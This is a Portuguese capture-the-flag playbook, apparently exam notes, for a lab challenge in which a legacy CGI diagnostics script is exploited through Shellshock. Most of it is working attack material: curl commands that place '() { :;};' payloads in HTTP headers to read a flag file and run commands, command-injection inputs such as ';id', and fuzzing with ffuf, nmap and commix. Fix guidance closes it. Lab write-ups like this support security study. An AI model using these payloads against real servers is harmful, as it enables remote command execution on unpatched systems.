# mt6 — Dinastia Legacy Diagnostics: `/cgi-bin/diag.cgi` sem parâmetros → Shellshock pelos headers

> Playbook reconstruído a partir do segundo write-up (não chegou à flag: tentou `; echo` no URL,
> que não tem onde entrar). Confirmado: o CGI corre comandos a cada pedido
> ([log](../evidence/logs/mt6-legacy-diagnostics.md)). O resto: Shellshock primeiro, depois
> parâmetros escondidos.

| | |
|---|---|
| Tipo | inj (OS command) |
| Alvo | `http://mt6.chal.deti:8085` → `/cgi-bin/diag.cgi` (gunicorn à frente) |
| CWEs dados | CWE-78 |
| Dificuldade | ? |
| Flag | não obtida |

## TL;DR (para o exame)

Página "legacy, never formally decommissioned" + `/cgi-bin/diag.cgi` que devolve
`cpu load / mem available / disk free` **diferentes a cada pedido** = um script (bash) que corre
comandos. Sem parâmetros à vista → **Shellshock**: o servidor passa os headers HTTP para variáveis
de ambiente do bash.
```bash
curl -s -H 'User-Agent: () { :;}; echo; /bin/cat /flag/flag' http://mt6.chal.deti:8085/cgi-bin/diag.cgi
```
Se não der: o mesmo em `Referer`, `Cookie`, `X-Anything`; depois procurar parâmetros
(`?host=`, `?target=`…) e injetar `;id`.

## Como reconhecer

- "Legacy", "predates the rewrite", "never decommissioned", `/cgi-bin/*.cgi` ou `*.sh` = era
  Shellshock (2014).
- A resposta traz `Content-type: text/plain` **no corpo** = saída crua de um CGI que a app
  (gunicorn) corre como subprocesso e devolve tal e qual → o ambiente do processo vem do pedido.
- CWE-78 sozinho + nenhum campo para preencher = a injeção não está num formulário.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| `curl -s $T/cgi-bin/diag.cgi` duas vezes | números diferentes | executa comandos a cada pedido |
| `-H 'User-Agent: () { :;}; echo; echo SHOCKED'` | `SHOCKED` na resposta | **Shellshock** confirmado |
| `-H 'User-Agent: () { :;}; /bin/sleep 5'` (`-w '%{time_total}'`) | ~5 s mais lento | Shellshock cego (sem saída) |
| o mesmo em `Referer:` / `Cookie:` / `X-Foo:` | idem | o header que o script exporta |
| `?host=127.0.0.1` / `?target=` / `?cmd=` | relatório muda | há parâmetro → injeção clássica |
| `?host=127.0.0.1;id` / `$(id)` / `%0aid` | `uid=` | CWE-78 clássico confirmado |

## Passo a passo

### 1. Shellshock (sem parâmetro nenhum)
```bash
export T=http://mt6.chal.deti:8085
for h in User-Agent Referer Cookie X-Forwarded-For Accept-Language; do
  echo "== $h"; curl -s -H "$h: () { :;}; echo; echo SHOCKED; /usr/bin/id" $T/cgi-bin/diag.cgi | head -5
done
curl -s -H 'User-Agent: () { :;}; echo; /bin/cat /flag/flag' $T/cgi-bin/diag.cgi
curl -s -H 'User-Agent: () { :;}; echo; /bin/ls -la / /flag' $T/cgi-bin/diag.cgi     # se a flag não estiver em /flag/flag
```
Caminhos **absolutos** (`/bin/cat`) — o `PATH` de um CGI pode estar vazio.
`nmap -p 8085 --script http-shellshock --script-args uri=/cgi-bin/diag.cgi mt6.chal.deti` confirma sozinho.

### 2. Parâmetros escondidos (se Shellshock não der)
```bash
ffuf -u "$T/cgi-bin/diag.cgi?FUZZ=127.0.0.1" -w wordlists/web/burp-parameter-names.txt -fs <tamanho normal>
curl -s "$T/cgi-bin/diag.cgi?host=127.0.0.1;id"
commix -u "$T/cgi-bin/diag.cgi?host=127.0.0.1" -p host --batch          # se aparecer um parâmetro
```
"Prints a short report about the **local network**" → procurar `host`, `ip`, `target`, `iface`,
`net`, `ping`.

### 3. Outros scripts legados
```bash
ffuf -u $T/cgi-bin/FUZZ -w wordlists/web/cgi-scripts.txt -mc all -fc 404
```

## Payload / exploit final (provável)

```bash
curl -s -H 'User-Agent: () { :;}; echo; /bin/cat /flag/flag' http://mt6.chal.deti:8085/cgi-bin/diag.cgi
```

## Porque funciona

O CGI é um script bash antigo. O servidor CGI copia os headers do pedido para variáveis de
ambiente (`HTTP_USER_AGENT`, …). O bash vulnerável (CVE-2014-6271) executa o que vem depois de uma
definição de função `() { :;};` ao importar essas variáveis, por isso qualquer header vira comando.

## Correção

Desligar o endpoint (está "por retirar" há anos); atualizar o bash; não correr scripts de shell
como CGI; se tiver de ficar, gerar o relatório em código (sem shell) e sem herdar headers no
ambiente.

## Becos sem saída / notas

- `; echo "here"` no fim do URL não faz nada: não há nenhum parâmetro a chegar ao comando. A mesma
  técnica repetida do mt4 — **cada alvo pede a técnica dele**: CGI legado sem input = Shellshock.

## Notas relacionadas

- [shellshock](../../../05-injection/shellshock.md) · [cmdi](../../../05-injection/cmdi.md) · [tools/commix](../../../tools/commix.md)
- paths: [cmdi](../../../paths/cmdi.md)
